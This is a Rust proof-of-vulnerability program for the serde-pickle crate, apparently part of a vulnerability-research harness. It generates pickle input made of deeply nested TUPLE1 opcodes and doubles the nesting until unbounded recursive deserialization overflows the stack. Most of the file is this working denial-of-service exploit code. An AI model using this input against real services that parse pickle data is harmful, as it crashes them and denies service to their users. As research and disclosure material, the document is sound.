// PoV: serde-pickle / serde — N + TUPLE1*n + STOP; from_slice into Value walks the tree recursively (serde Deserializer) with no depth limit
// Amplifier: N + TUPLE1*n + STOP; from_slice into Value walks the tree recursively (serde Deserializer) with no depth limit
// Expected terminal signal: stack overflow (StackOverflow analog).
//
//   cargo run --release --bin pov-01-serde        # escalate

fn generate(n: u64) -> Vec<u8> {
    let n = n as usize;
    let mut v = Vec::with_capacity(n + 2);
    v.push(b'N');
    for _ in 0..n {
        v.push(0x85);
    }
    v.push(b'.');
    v
}

fn consume(data: &[u8]) -> Result<(), String> {
    match serde_pickle::from_slice::<serde_pickle::Value>(data, serde_pickle::DeOptions::new()) {
        Ok(_v) => Ok(()),
        Err(e) => Err(e.to_string()),
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
